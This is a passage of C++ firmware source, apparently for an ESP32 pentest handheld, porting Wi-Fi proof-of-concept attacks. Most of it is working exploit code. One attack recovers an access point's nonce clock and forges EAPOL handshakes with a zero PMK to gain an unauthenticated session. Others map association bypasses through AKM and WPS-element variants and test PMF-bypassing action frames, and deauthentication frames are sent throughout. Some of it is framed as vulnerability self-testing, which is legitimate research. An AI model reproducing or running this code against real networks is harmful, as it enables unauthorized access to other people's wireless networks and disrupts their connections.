constexpr double BOOT_TO_BSS_SEC = 16.824;
constexpr uint32_t CLOCK_WINDOW_TICKS = 30000; // +/-120 s around the beacon estimate
constexpr uint32_t SLIP_WINDOW_TICKS = 400;    // reduced window for the one-slip clock pass
constexpr int PREDICT_WINDOW = 40;             // ticks either side of a phase centre
constexpr int PHASES = 5;
constexpr int ATTEMPTS = 4;
constexpr size_t BURST = 128;                  // candidate pairs per nonce phase

int64_t beaconTsf() {
    int64_t v = 0;
    for (int i = 0; i < 8; i++) v |= (int64_t)g_beacon.tsf[i] << (8 * i);
    return v;
}

// Coarse AP jiffies at a local monotonic time, from the beacon TSF.
bool estimateTickUs(int64_t atUs, double &tick) {
    if (!g_beacon.seen) return false;
    double dtSec = (double)(atUs - g_beacon.atUs) / 1e6;
    tick = INITIAL_JIFFIES + (BOOT_TO_BSS_SEC + beaconTsf() / 1e6 + dtSec) * JIFFIES_HZ;
    return true;
}

// Recover the AP's jiffies counter from a donor ANonce: try GenRandom(BSSID,
// tick) around the beacon estimate, nearest-offset-first (0, -1, +1, -2, +2...),
// for 64-bit then 32-bit jiffies widths. A cheaper slip pass over a reduced
// window follows each width (a jiffy boundary may fall inside GenRandom).
bool findClock(const uint8_t nonce[32], double centre, int &foundBits, int64_t &foundTick,
               int &foundSlip) {
    for (int pass = 0; pass < 2; pass++) {
        int bits = pass == 0 ? 64 : 32;
        int64_t base = (int64_t)llround(centre);
        if (bits == 32) base &= 0xffffffffLL;
        for (uint32_t d = 0; d <= CLOCK_WINDOW_TICKS; d++) {
            for (int sign = 0; sign < (d ? 2 : 1); sign++) {
                int64_t raw = base + (sign ? (int64_t)d : -(int64_t)d);
                int64_t t;
                if (bits == 64) {
                    if (raw < 0) continue;
                    t = raw;
                } else t = raw & 0xffffffffLL;
                uint8_t out[32];
                genRandom(g_targetBssid, (uint64_t)t, bits, -1, out);
                if (memcmp(out, nonce, 32) == 0) {
                    foundBits = bits;
                    foundTick = t;
                    foundSlip = -1;
                    return true;
                }
            }
            if ((d & 0x3ff) == 0) {
                Serial.printf("[mtpoc] zpmk: clock %d-bit no-slip pass, offset %lu/%lu\n", bits,
                              (unsigned long)d, (unsigned long)CLOCK_WINDOW_TICKS);
                if (check(EscPress)) return false;
            }
        }
        Serial.printf("[mtpoc] zpmk: clock %d-bit slip pass, window +/-%lu\n", bits,
                      (unsigned long)SLIP_WINDOW_TICKS);
        for (uint32_t d = 0; d <= SLIP_WINDOW_TICKS; d++) {
            for (int sign = 0; sign < (d ? 2 : 1); sign++) {
                int64_t raw = base + (sign ? (int64_t)d : -(int64_t)d);
                int64_t t;
                if (bits == 64) {
                    if (raw < 0) continue;
                    t = raw;
                } else t = raw & 0xffffffffLL;
                uint8_t cands[33][32];
                genRandomCandidates(g_targetBssid, (uint64_t)t, bits, cands);
                for (int s = 0; s < 32; s++) {
                    if (memcmp(cands[s + 1], nonce, 32) != 0) continue;
                    foundBits = bits;
                    foundSlip = s;
                    foundTick = s == 0 ? (t + 1) & (bits == 64 ? -1LL : 0xffffffffLL) : t;
                    return true;
                }
            }
            if ((d & 0x3f) == 0 && check(EscPress)) return false;
        }
    }
    return false;
}

struct PendingTk {
    uint8_t tk[16];
    uint32_t deadline;
    int64_t tick;
    int slip;
    uint64_t pn;
};

// Drain captured protected frames, trying each pending candidate key.
bool pollZpmkReplies(std::vector<PendingTk> &pend, const IPAddress &senderIp,
                     const IPAddress &targetIp, PendingTk *&hit) {
    while (g_protTail != g_protHead) {
        uint8_t tail = g_protTail;
        g_protTail = (g_protTail + 1) % PROT_RING_SIZE;
        const uint8_t *f = (const uint8_t *)g_protBuf[tail];
        uint16_t flen = g_protLen[tail];
        for (auto &e : pend) {
            if (e.deadline && (int32_t)(millis() - e.deadline) > 0) continue;
            std::vector<uint8_t> plain;
            if (!ccmpDecrypt(e.tk, f, flen, plain)) continue;
            if (validArpReply(plain, senderIp, targetIp)) {
                hit = &e;
                return true;
            }
        }
    }
    return false;
}

// Rollover tick to prioritise, like mtpoc slip_offset_for(): 0, -1, +1, -2, +2, ...
int slipOffsetFor(int attempt, int phase) {
    int index = (attempt - 1) * PHASES + phase;
    if (index == 0) return 0;
    int step = (index + 1) / 2;
    return (index & 1) ? -step : step;
}

// A full zero-PMK association + candidate burst attempt.
// Returns: 0 = no verified reply, 1 = AFFECTED, -1 = abort/inconclusive signal.
int zpmkAttempt(const std::vector<uint8_t> &sta, const TargetInfo &target,
                const std::vector<uint8_t> &r2, const std::vector<uint8_t> &r3wsc,
                const std::vector<uint8_t> &r3, int clockBits, int64_t correction, int attemptNo,
                bool &aborted, int64_t &hitTick, int &hitSlip, String &stage) {
    sendFrame(buildDeauth(sta, 3));
    delay(50);

    // Residue-leaving primer: RSN{PSK,SAE, caps 0} must be REFUSED.
    resetSlot(PMK_STA_INDEX);
    if (!sendFrame(buildAuth(sta))) { stage = "auth tx failed"; return -1; }
    if (!waitFor(g_rx[PMK_STA_INDEX].authSeen, 1000, aborted)) { stage = "auth timeout"; return -1; }
    if (g_rx[PMK_STA_INDEX].authStatus != 0) { stage = "auth refused"; return -1; }

    if (!sendFrame(buildAssocIe(sta, target.ssid, r2))) { stage = "primer tx failed"; return -1; }
    if (!waitFor(g_rx[PMK_STA_INDEX].assocSeen, 1500, aborted)) { stage = "primer timeout"; return -1; }
    uint16_t primerStatus = g_rx[PMK_STA_INDEX].assocStatus;
    Serial.printf("[mtpoc] zpmk: primer RSN{PSK,SAE,caps0} status=%u\n", primerStatus);
    if (primerStatus == 0) { stage = "primer accepted (no residue)"; return -1; }

    // Second association: RSN{SAE, PMF-required} + WPS element must be accepted.
    resetSlot(PMK_STA_INDEX);
    if (!sendFrame(buildAssocIe(sta, target.ssid, r3wsc))) { stage = "wps assoc tx failed"; return -1; }
    if (!waitFor(g_rx[PMK_STA_INDEX].assocSeen, 1500, aborted)) { stage = "wps assoc timeout"; return -1; }
    Serial.printf("[mtpoc] zpmk: assoc RSN{SAE,PMF}+WSC status=%u\n", g_rx[PMK_STA_INDEX].assocStatus);
    if (g_rx[PMK_STA_INDEX].assocStatus != 0) { stage = "wps assoc refused"; return -1; }

    delay(500);
    int64_t t0 = 0;
    for (int i = 0; i < 2; i++) {
        t0 = esp_timer_get_time();
        sendFrame(buildEapolStart(sta));
        delay(50);
    }
    double centreD;
    if (!estimateTickUs(t0 + 1000, centreD)) { stage = "lost beacon clock"; return -1; }
    int64_t centre = ((int64_t)llround(centreD) + correction);
    if (clockBits == 32) centre &= 0xffffffffLL;

    std::vector<PendingTk> pending;
    uint16_t seq = 0x100;
    const uint8_t Z6[6] = {};
    const uint8_t Z32[32] = {};

    for (int phase = 0; phase < PHASES && !aborted; phase++) {
        // The AP regenerates the ANonce once per message-1 retry, ~1 s apart.
        int64_t phaseTargetUs = t0 + phase * 1000000LL + (phase ? 80000 : 0);
        while (esp_timer_get_time() < phaseTargetUs) {
            PendingTk *hit = nullptr;
            if (pollZpmkReplies(pending, target.localIp, target.gatewayIp, hit)) {
                hitTick = hit->tick; hitSlip = hit->slip; return 1;
            }
            if (check(EscPress)) { aborted = true; return -1; }
            vTaskDelay(pdMS_TO_TICKS(5));
        }
        if (esp_timer_get_time() >= t0 + (phase + 1) * 1000000LL - 10000) {
            Serial.printf("[mtpoc] zpmk: phase %d skipped, nonce window overran\n", phase + 1);
            continue;
        }
        int64_t phaseCentre = centre + (int64_t)llround(phase * JIFFIES_HZ);
        if (clockBits == 32) phaseCentre &= 0xffffffffLL;
        int64_t slipTick = phaseCentre + slipOffsetFor(attemptNo, phase);
        if (clockBits == 32) slipTick &= 0xffffffffLL;

        // Candidate list like mtpoc candidate_list(): nonce-deduplicated no-slip
        // ticks +-PREDICT_WINDOW first (offsets 0,-1,+1,...), then one-slip
        // candidates tick-by-tick starting at slip_tick, capped at BURST.
        struct Cand {
            int64_t tick;
            int slip;
            uint8_t anonce[32];
        };
        std::vector<Cand> cands;
        std::vector<std::vector<uint8_t>> seen;
        auto addCand = [&](int64_t t, int slip, const uint8_t anonce[32]) {
            if (cands.size() >= BURST) return;
            for (auto &s : seen)
                if (memcmp(s.data(), anonce, 32) == 0) return;
            seen.push_back(std::vector<uint8_t>(anonce, anonce + 32));
            Cand c;
            c.tick = t;
            c.slip = slip;
            memcpy(c.anonce, anonce, 32);
            cands.push_back(c);
        };
        std::vector<int64_t> tickOrder;
        for (int off = 0; off <= PREDICT_WINDOW && cands.size() < BURST; off++) {
            for (int sign = 0; sign < (off ? 2 : 1); sign++) {
                int64_t raw = phaseCentre + (sign ? (int64_t)off : -(int64_t)off);
                if (clockBits == 64 && raw < 0) continue;
                int64_t t = clockBits == 32 ? raw & 0xffffffffLL : raw;
                tickOrder.push_back(t);
                uint8_t an[32];
                genRandom(Z6, (uint64_t)t, clockBits, -1, an);
                addCand(t, -1, an);
            }
        }
        // slip groups: slip_tick first, then the remaining ticks in order.
        std::vector<int64_t> slipTicks;
        for (int64_t t : tickOrder) {
            if (t == slipTick) slipTicks.insert(slipTicks.begin(), t);
        }
        for (int64_t t : tickOrder)
            if (t != slipTick) slipTicks.push_back(t);
        for (int64_t t : slipTicks) {
            if (cands.size() >= BURST) break;
            uint8_t cc[33][32];
            genRandomCandidates(Z6, (uint64_t)t, clockBits, cc);
            for (int s = 0; s < 32 && cands.size() < BURST; s++)
                addCand(s == 0 ? (t + 1) & (clockBits == 64 ? -1LL : 0xffffffffLL) : t, s == 0 ? -1 : s,
                        cc[s + 1]);
        }

        uint32_t sent = 0;
        for (auto &cand : cands) {
            if (aborted) break;
            uint8_t snonce[32];
            for (int i = 0; i < 8; i++) {
                uint32_t r = esp_random();
                memcpy(snonce + i * 4, &r, 4);
            }
            uint8_t ptk[48];
            ptkSha256(Z32, Z6, Z6, cand.anonce, snonce, ptk);

            std::vector<uint8_t> m2 = buildEapolKey(0x0108, (uint64_t)(phase + 1), snonce, r3);
            uint8_t mic[16];
            aesCmac(ptk, m2.data(), m2.size(), mic);
            setEapolMic(m2, mic);
            std::vector<uint8_t> m4 = buildEapolKey(0x0308, (uint64_t)(phase + 2), Z32, {});
            aesCmac(ptk, m4.data(), m4.size(), mic);
            setEapolMic(m4, mic);

            seq = (seq + 1) & 0xfff;
            sendFrame(buildDataToAp(sta, g_targetBssid, ETYPE_EAPOL, m2.data(), m2.size(), seq));
            seq = (seq + 1) & 0xfff;
            sendFrame(buildDataToAp(sta, g_targetBssid, ETYPE_EAPOL, m4.data(), m4.size(), seq));
            for (int p = 0; p < 2; p++) {
                seq = (seq + 1) & 0xfff;
                sendFrame(buildCcmpArpProbe(sta.data(), ptk + 32, target.localIp, target.gatewayIp,
                                            seq, p + 1));
            }
            PendingTk e;
            memcpy(e.tk, ptk + 32, 16);
            e.deadline = millis() + 600;
            e.tick = cand.tick;
            e.slip = cand.slip;
            e.pn = 2;
            pending.push_back(e);
            sent++;

            // --reprobe 1,3 equivalent: one more probe (new PN) for the
            // candidates sent 1 and 3 groups ago; their key may now be live.
            for (int lag : {1, 3}) {
                int idx = (int)pending.size() - 1 - lag;
                if (idx < 0) continue;
                PendingTk &h = pending[idx];
                h.deadline = millis() + 600;
                h.pn++;
                seq = (seq + 1) & 0xfff;
                sendFrame(buildCcmpArpProbe(sta.data(), h.tk, target.localIp, target.gatewayIp, seq,
                                            h.pn));
            }

            PendingTk *hit = nullptr;
            if (pollZpmkReplies(pending, target.localIp, target.gatewayIp, hit)) {
                hitTick = hit->tick; hitSlip = hit->slip; return 1;
            }
            if (check(EscPress)) { aborted = true; break; }
        }
        Serial.printf("[mtpoc] zpmk: phase %d/%d sent %u candidates\n", phase + 1, PHASES,
                      (unsigned)sent);

        // End of phase: give the last probes their reply window.
        uint32_t end = millis() + 400;
        while (millis() < end) {
            PendingTk *hit = nullptr;
            if (pollZpmkReplies(pending, target.localIp, target.gatewayIp, hit)) {
                hitTick = hit->tick; hitSlip = hit->slip; return 1;
            }
            if (check(EscPress)) { aborted = true; return -1; }
            vTaskDelay(pdMS_TO_TICKS(5));
        }
    }
    return 0;
}

void runZeroPmkTest(const TargetInfo &target) {
    drawMainBorderWithTitle("MTPoC Zero-PMK");
    padprintln("SSID: " + target.ssid);
    padprintln("ESC aborts");
    Serial.println("[mtpoc] zpmk: starting (PoC 02 --wpa2 port)");

    bool aborted = false;
    String stage;
    String verdict;
    int64_t hitTick = 0;
    int hitSlip = -1;
    int clockBits = 0;
    int clockSlip = -1;
    bool clockOk = false;
    int64_t correction = 0;
    int affected = 0;

    if (!WiFi.isConnected()) {
        displayError("Connect to Wi-Fi first", true);
        return;
    }
    memcpy(g_pmkSta, staAddress(PMK_STA_INDEX).data(), 6);
    g_donor.seen = false;
    g_beacon.seen = false;
    g_protHead = 0;
    g_protTail = 0;

    if (!startConnectedRadio()) {
        displayError("Promiscuous start failed", true);
        return;
    }

    // 1) beacon clock
    waitFor(g_beacon.seen, 2500, aborted);
    Serial.println("[mtpoc] zpmk: beacon " + String(g_beacon.seen ? "captured" : "MISSING"));

    // 2) donor M1: try a bypass-associated donor station first.
    std::vector<uint8_t> donorSta = staAddress(DATA_STA_INDEX);
    if (!aborted && g_beacon.seen) {
        resetSlot(DATA_STA_INDEX);
        sendFrame(buildAuth(donorSta));
        if (waitFor(g_rx[DATA_STA_INDEX].authSeen, 1000, aborted) && g_rx[DATA_STA_INDEX].authStatus == 0) {
            sendFrame(buildAssoc(donorSta, target.ssid, 1)); // RSN+TAIL+WSC (accepted variant)
            if (waitFor(g_rx[DATA_STA_INDEX].assocSeen, 1500, aborted) &&
                g_rx[DATA_STA_INDEX].assocStatus == 0) {
                sendFrame(buildEapolStart(donorSta));
                waitFor(g_donor.seen, 4000, aborted);
            }
        }
        sendFrame(buildDeauth(donorSta, 9));
        Serial.println("[mtpoc] zpmk: donor-STA M1 " + String(g_donor.seen ? "captured" : "not seen"));
    }

    // 3) donor M1 fallback: sniff our own station's re-handshake.
    if (!aborted && !g_donor.seen) {
        String pwd = bruceConfig.getWifiPassword(target.ssid);
        if (pwd.length()) {
            Serial.println("[mtpoc] zpmk: donor fallback - reconnecting own STA");
            WiFi.disconnect(false, false);
            delay(300);
            WiFi.begin(target.ssid.c_str(), pwd.c_str());
            uint32_t w0 = millis();
            while (millis() - w0 < 12000 && !g_donor.seen) {
                if (check(EscPress)) { aborted = true; break; }
                vTaskDelay(pdMS_TO_TICKS(20));
            }
            uint32_t c0 = millis();
            while (millis() - c0 < 12000 && !WiFi.isConnected()) vTaskDelay(pdMS_TO_TICKS(50));
            Serial.println("[mtpoc] zpmk: own-STA M1 " + String(g_donor.seen ? "captured" : "MISSING") +
                           ", link " + String(WiFi.isConnected() ? "back" : "DOWN"));
        }
    }

    // 4) calibrate the AP jiffies clock against the donor ANonce.
    double centre = 0;
    if (!aborted && g_donor.seen && estimateTickUs(g_donor.atUs, centre)) {
        int64_t foundTick = 0;
        Serial.println("[mtpoc] zpmk: searching GenRandom tick around estimate...");
        uint32_t s0 = millis();
        if (findClock(g_donor.nonce, centre, clockBits, foundTick, clockSlip)) {
            correction = foundTick - (int64_t)llround(centre);
            clockOk = true;
            Serial.printf(
                "[mtpoc] zpmk: clock recovered, tick %lld slip %d bits %d correction %+lld (%lums)\n",
                (long long)foundTick, clockSlip, clockBits, (long long)correction, millis() - s0);
        } else {
            Serial.printf("[mtpoc] zpmk: no GenRandom match in +-%lu ticks (%lums)\n",
                          (unsigned long)CLOCK_WINDOW_TICKS, millis() - s0);
        }
    }

    // 5) the attack itself.
    const uint8_t AKMS[] = {2, 8};   // PSK + SAE
    const uint8_t AKM_SAE = 8;
    std::vector<uint8_t> r2 = buildRsn(AKMS, 2, 0);
    std::vector<uint8_t> r3 = buildRsn(&AKM_SAE, 1, 0x00c0);
    std::vector<uint8_t> r3wsc = r3;
    appendBytes(r3wsc, WSC_LONG, sizeof(WSC_LONG));

    // Like the reference: without a recovered tick the run falls back to the
    // coarse beacon clock (correction = 0) and still sends its candidates.
    if (!aborted && g_beacon.seen) {
        if (!clockOk)
            Serial.println("[mtpoc] zpmk: using the coarse clock only (no GenRandom M1 match)");
        for (int attempt = 1; attempt <= ATTEMPTS && !aborted && !affected; attempt++) {
            Serial.printf("[mtpoc] zpmk: attempt %d/%d\n", attempt, ATTEMPTS);
            std::vector<uint8_t> sta = staAddress(PMK_STA_INDEX);
            int r = zpmkAttempt(sta, target, r2, r3wsc, r3, clockBits, correction, attempt,
                                aborted, hitTick, hitSlip, stage);
            if (r == 1) affected = 1;
            else if (r == -1 && !aborted) Serial.println("[mtpoc] zpmk: " + stage);
        }
    }

    sendFrame(buildDeauth(staAddress(PMK_STA_INDEX), 9));
    stopConnectedRadio();

    if (aborted) verdict = "INCOMPLETE: aborted by user";
    else if (affected)
        verdict = "AFFECTED: zero-PMK session established (tick " + String((long long)hitTick) +
                  ", slip " + String(hitSlip) + ")";
    else if (!g_beacon.seen) verdict = "INCONCLUSIVE: no beacon captured";
    else if (!clockOk)
        verdict = "NOT REPRODUCED: ANonce is not GenRandom in the searched range "
                  "and no valid PTK among coarse-clock candidates (" +
                  stage + ")";
    else verdict = "NOT REPRODUCED: no valid PTK among the tick candidates (" + stage + ")";
    Serial.println("[mtpoc] ZERO-PMK VERDICT: " + verdict);

    String report = "Zero-PMK session test (mtpoc PoC 02, --wpa2)\n\n";
    report += "Beacon clock: " + String(g_beacon.seen ? "yes" : "no") + "\n";
    report += "Donor M1: " + String(g_donor.seen ? macToString(g_donor.sta) : "none") + "\n";
    report += "GenRandom clock: " + String(clockOk ? "recovered (bits " + String(clockBits) + ")" : "not matched") + "\n";
    report += "Own link: " + String(WiFi.isConnected() ? "up" : "down") + "\n\n";
    report += verdict + "\n";
    showSelfTestReport("MTPoC zero-PMK", report);
}

// ---- probe matrix: which assoc paths the WSC-IE bypass opens ----

String akmName(uint8_t a) {
    switch (a) {
        case 1: return "802.1X";
        case 2: return "PSK";
        case 3: return "FT-802.1X";
        case 4: return "FT-PSK";
        case 5: return "802.1X-SHA256";
        case 6: return "PSK-SHA256";
        case 8: return "SAE";
        case 9: return "FT-SAE";
        case 11: return "802.1X-SuiteB";
        case 12: return "802.1X-SuiteB192";
        case 13: return "FT-802.1X-SHA384";
        case 14: return "FILS-SHA256";
        case 15: return "FILS-SHA384";
        case 16: return "FT-FILS-SHA256";
        case 17: return "FT-FILS-SHA384";
        case 18: return "OWE";
        case 24: return "SAE-EXT-KEY";
        default: return "AKM" + String(a);
    }
}

struct MatrixRow {
    String label;
    String outcome;
};

// auth + assoc for a caller-supplied IE blob on one scratch station.
void probeAssocRow(
    const TargetInfo &target, const std::vector<uint8_t> &ies, const String &label, bool &aborted,
    MatrixRow &row
) {
    row.label = label;
    std::vector<uint8_t> sta = staAddress(PMK_STA_INDEX);
    sendFrame(buildDeauth(sta, 5));
    delay(150);
    resetSlot(PMK_STA_INDEX);
    // One retry on timeout: RF drops are common and would masquerade as a drop.
    for (int retry = 0; retry < 2 && !g_rx[PMK_STA_INDEX].authSeen && !aborted; retry++) {
        if (!sendFrame(buildAuth(sta))) break;
        waitFor(g_rx[PMK_STA_INDEX].authSeen, 1000, aborted);
    }
    if (!g_rx[PMK_STA_INDEX].authSeen) {
        row.outcome = aborted ? "aborted" : "auth timeout";
        return;
    }
    if (g_rx[PMK_STA_INDEX].authStatus != 0) {
        row.outcome = "auth refused " + String(g_rx[PMK_STA_INDEX].authStatus);
        return;
    }
    for (int retry = 0; retry < 2 && !g_rx[PMK_STA_INDEX].assocSeen && !aborted; retry++) {
        if (!sendFrame(buildAssocIe(sta, target.ssid, ies))) break;
        waitFor(g_rx[PMK_STA_INDEX].assocSeen, 1500, aborted);
    }
    if (!g_rx[PMK_STA_INDEX].assocSeen) {
        row.outcome = aborted ? "aborted" : "timeout";
        return;
    }
    row.outcome = g_rx[PMK_STA_INDEX].assocStatus == 0
                      ? "ACCEPTED aid=" + String(g_rx[PMK_STA_INDEX].assocAid)
                      : "refused " + String(g_rx[PMK_STA_INDEX].assocStatus);
}

void runProbeMatrix(const TargetInfo &target) {
    drawMainBorderWithTitle("MTPoC Matrix");
    padprintln("SSID: " + target.ssid);
    padprintln("Probing assoc paths...");
    padprintln("ESC aborts");
    Serial.println("[mtpoc] matrix: starting (WSC variants + AKM bypass map)");

    if (!startRadio((uint8_t)target.channel)) {
        displayError("Wi-Fi radio start failed", true);
        return;
    }

    bool aborted = false;
    g_beacon.seen = false;
    g_beaconRsn.seen = false;
    waitFor(g_beacon.seen, 2500, aborted);

    if (g_beaconRsn.seen && g_beaconRsn.rsnSeen) {
        String akmList;
        for (uint8_t i = 0; i < g_beaconRsn.akmCount; i++) {
            if (i) akmList += ",";
            akmList += akmName(g_beaconRsn.akms[i]);
        }
        Serial.println("[mtpoc] beacon RSN: AKMs " + akmList + ", WPA1=" + String(g_beaconRsn.wpaSeen) +
                       ", PMF capable=" + String(g_beaconRsn.pmfCapable) +
                       " required=" + String(g_beaconRsn.pmfRequired));
    } else {
        Serial.println("[mtpoc] beacon: no RSN element" + String(g_beaconRsn.wpaSeen ? " (WPA1 only)" : ""));
    }

    std::vector<MatrixRow> rows;
    auto row = [&](const std::vector<uint8_t> &ies, const String &label) {
        MatrixRow r;
        probeAssocRow(target, ies, label, aborted, r);
        rows.push_back(r);
        Serial.println("[mtpoc] matrix " + r.label + " -> " + r.outcome);
        delay(150);
    };

    std::vector<uint8_t> base;
    appendBytes(base, RSN_PSK_PMF, sizeof(RSN_PSK_PMF));
    appendBytes(base, TAIL, sizeof(TAIL));

    // WSC IE variants against the known-good PSK element, plus the real
    // bypass shape: WSC IE present but no RSN element at all (PoC 01 variant C).
    row(base, "RSN+TAIL no-WSC");
    std::vector<uint8_t> v = base;
    appendBytes(v, WSC_MIN, sizeof(WSC_MIN));
    row(v, "RSN+WSC_MIN");
    v = base;
    appendBytes(v, WSC_SHORT, sizeof(WSC_SHORT));
    row(v, "RSN+WSC_SHORT");
    v = base;
    appendBytes(v, WSC_LONG, sizeof(WSC_LONG));
    row(v, "RSN+WSC_LONG");
    v.clear();
    appendBytes(v, TAIL, sizeof(TAIL));
    appendBytes(v, WSC_SHORT, sizeof(WSC_SHORT));
    row(v, "no-RSN+WSC");

    // AKM bypass map: same caps (0x0080) and WSC_SHORT as the accepted variant B.
    const uint8_t AKM_LIST[] = {2, 8, 18, 1, 4, 6, 5, 3, 9, 14, 15, 16, 24, 13};
    for (uint8_t akm : AKM_LIST) {
        if (aborted) break;
        std::vector<uint8_t> rsn = buildRsn(&akm, 1, 0x0080);
        appendBytes(rsn, TAIL, sizeof(TAIL));
        appendBytes(rsn, WSC_SHORT, sizeof(WSC_SHORT));
        row(rsn, akmName(akm));
    }

    // PoC 02/03 path probes: SAE variants + the multi-AKM primer element.
    if (!aborted) {
        const uint8_t both[] = {2, 8};
        std::vector<uint8_t> r = buildRsn(both, 2, 0);
        appendBytes(r, WSC_LONG, sizeof(WSC_LONG));
        row(r, "PSK+SAE+WSC (primer)");
        r = buildRsn(&both[1], 1, 0x00c0);
        appendBytes(r, WSC_LONG, sizeof(WSC_LONG));
        row(r, "SAE/PMF-req+WSC (zpmk)");
        r = buildRsn(&both[1], 1, 0x00c0);
        row(r, "SAE/PMF-req plain");
    }

    sendFrame(buildDeauth(staAddress(PMK_STA_INDEX), 9));
    cleanupStations();
    stopRadio();

    // An accept is only suspicious when the AKM is not in the beacon's own
    // list or no RSN element was sent at all; advertised AKMs are normal.
    auto advertised = [&](const String &label) {
        for (uint8_t i = 0; i < g_beaconRsn.akmCount; i++)
            if (label == akmName(g_beaconRsn.akms[i])) return true;
        return false;
    };
    String bypassed, normal;
    for (const MatrixRow &r : rows) {
        if (!r.outcome.startsWith("ACCEPTED")) continue;
        if (r.label.startsWith("RSN") || advertised(r.label)) normal += "  " + r.label + "\n";
        else bypassed += "  " + r.label + "\n";
    }

    String verdict;
    if (aborted) verdict = "INCOMPLETE: aborted by user";
    else if (bypassed.length())
        verdict = "AFFECTED: assoc accepted without advertised AKM/RSN:\n" + bypassed +
                  "(normal accepts: see rows)";
    else
        verdict = "AKM validation intact: only advertised AKMs accepted " +
                  String(bypassed.length() ? "" : "(see WSC rows for the PoC 01 path)");
    Serial.println("[mtpoc] MATRIX VERDICT:\n" + verdict);

    String report = "Assoc probe matrix\n\n";
    if (g_beaconRsn.seen && g_beaconRsn.rsnSeen) {
        report += "Beacon AKMs:";
        for (uint8_t i = 0; i < g_beaconRsn.akmCount; i++) report += " " + akmName(g_beaconRsn.akms[i]);
        report += "\nPMF: " + String(g_beaconRsn.pmfRequired ? "required" : g_beaconRsn.pmfCapable ? "capable" : "no") +
                  "  WPA1: " + String(g_beaconRsn.wpaSeen ? "yes" : "no") + "\n\n";
    }
    for (const MatrixRow &r : rows) report += r.label + ": " + r.outcome + "\n";
    report += "\n" + verdict;
    showSelfTestReport("MTPoC matrix", report);
}

// ---- PoC 09, self-victim form: unprotected category-bit-set action frames ----

// Neighbor Report Request: Radio Measurement category (5 or 0x85), action 4,
// SSID element with the network's own SSID - exactly as mtpoc builds it.
std::vector<uint8_t> buildNrRequest(const std::vector<uint8_t> &sta, uint8_t category,
                                    const String &ssid, uint16_t seq) {
    std::vector<uint8_t> frame = mgmtHeader(0x00d0, sta, seq);
    frame.push_back(category);
    frame.push_back(4);
    frame.push_back(0);
    frame.push_back((uint8_t)ssid.length());
    appendBytes(frame, reinterpret_cast<const uint8_t *>(ssid.c_str()), ssid.length());
    return frame;
}

void runPmfCategoryTest(const TargetInfo &target) {
    drawMainBorderWithTitle("MTPoC PMF CatBit");
    padprintln("Victim: this device's own link");
    padprintln("SSID: " + target.ssid);
    padprintln("ESC aborts");
    Serial.println("[mtpoc] pmf-catbit self-test: starting (PoC 09)");

    bool aborted = false;
    String verdict;

    if (!startConnectedRadio()) {
        displayError("Promiscuous mode failed", true);
        return;
    }
    g_beacon.seen = false;
    g_beaconRsn.seen = false;
    waitFor(g_beacon.seen, 2500, aborted);

    if (!g_beaconRsn.seen || !g_beaconRsn.rsnSeen || (!g_beaconRsn.pmfCapable && !g_beaconRsn.pmfRequired)) {
        stopConnectedRadio();
        verdict = "INCONCLUSIVE: AP does not advertise 802.11w PMF";
        Serial.println("[mtpoc] PMF VERDICT: " + verdict);
        showSelfTestReport("MTPoC PMF catbit", "PoC 09 needs a PMF-protected link.\n\n" + verdict + "\n");
        return;
    }
    Serial.printf("[mtpoc] pmf: beacon MFPC=%d MFPR=%d\n", g_beaconRsn.pmfCapable, g_beaconRsn.pmfRequired);

    // Reconnect our own station with PMF required: the only PMF client we touch.
    String pwd = bruceConfig.getWifiPassword(target.ssid);
    if (!pwd.length()) {
        stopConnectedRadio();
        verdict = "INCONCLUSIVE: no saved password for this SSID";
        Serial.println("[mtpoc] PMF VERDICT: " + verdict);
        showSelfTestReport("MTPoC PMF catbit", "PoC 09 needs a PMF-protected link.\n\n" + verdict + "\n");
        return;
    }
    wifi_config_t cfg = {};
    esp_wifi_get_config(WIFI_IF_STA, &cfg);
    cfg.sta.pmf_cfg.capable = true;
    cfg.sta.pmf_cfg.required = true;
    esp_wifi_set_config(WIFI_IF_STA, &cfg);
    WiFi.disconnect(false, false);
    delay(300);
    WiFi.begin(target.ssid.c_str(), pwd.c_str());
    uint32_t c0 = millis();
    while (millis() - c0 < 15000 && !WiFi.isConnected()) {
        if (check(EscPress)) { aborted = true; break; }
        vTaskDelay(pdMS_TO_TICKS(50));
    }

    if (!WiFi.isConnected()) {
        stopConnectedRadio();
        verdict = "INCONCLUSIVE: STA would not connect with PMF required";
        Serial.println("[mtpoc] PMF VERDICT: " + verdict);
        showSelfTestReport("MTPoC PMF catbit", "PoC 09 needs a PMF-protected link.\n\n" + verdict + "\n");
        return;
    }
    Serial.println("[mtpoc] pmf: reconnected with PMF required");

    // Make sure promiscuous survived the reconnect.
    startConnectedRadio();
    esp_wifi_get_mac(WIFI_IF_STA, g_victimMac);
    std::vector<uint8_t> victim(g_victimMac, g_victimMac + 6);
    g_pmfReplySeen = false;

    int replies = 0;
    for (int round = 1; round <= 3 && !aborted && replies == 0; round++) {
        // control: plain category 5 (unprotected bit clear is itself a PMF
        // violation; a correct AP drops it too)
        sendFrame(buildNrRequest(victim, 0x05, target.ssid, 0x40 + round));
        uint32_t w0 = millis();
        while (millis() - w0 < 500) {
            if (g_pmfReplySeen) { replies++; break; }
            if (check(EscPress)) { aborted = true; break; }
            vTaskDelay(pdMS_TO_TICKS(5));
        }
        // test: same request with the category's top bit set
        sendFrame(buildNrRequest(victim, 0x85, target.ssid, 0x50 + round));
        w0 = millis();
        while (millis() - w0 < 500) {
            if (g_pmfReplySeen) { replies++; break; }
            if (check(EscPress)) { aborted = true; break; }
            vTaskDelay(pdMS_TO_TICKS(5));
        }
        Serial.printf("[mtpoc] pmf: round %d done, protected replies=%d\n", round, replies);
    }

    stopConnectedRadio();

    if (aborted) verdict = "INCOMPLETE: aborted by user";
    else if (replies)
        verdict = "AFFECTED: AP answered the category-bit action frame with a protected frame";
    else
        verdict = "NOT REPRODUCED: no protected replies to unprotected/spoofed action frames "
                  "(if the link really was PMF, the AP dropped both correctly)";
    Serial.println("[mtpoc] PMF VERDICT: " + verdict);

    String report = "PMF category-bit self-test (mtpoc PoC 09)\n\n";
    report += "Beacon PMF: " + String(g_beaconRsn.pmfRequired ? "required" : "capable") + "\n";
    report += "Own STA reconnected with PMF required: yes\n";
    report += "Protected action replies: " + String(replies) + "\n\n";
    report += verdict + "\n";
    showSelfTestReport("MTPoC PMF catbit", report);
}

// ---- neighborhood survey: condensed PoC-01 check + passive beacon analysis ----
// For every scanned AP: capture its beacon (AKM list, 802.11w bits, WPA1/WPS
// markers - all passive), then run the three PoC 01 discriminating probes:
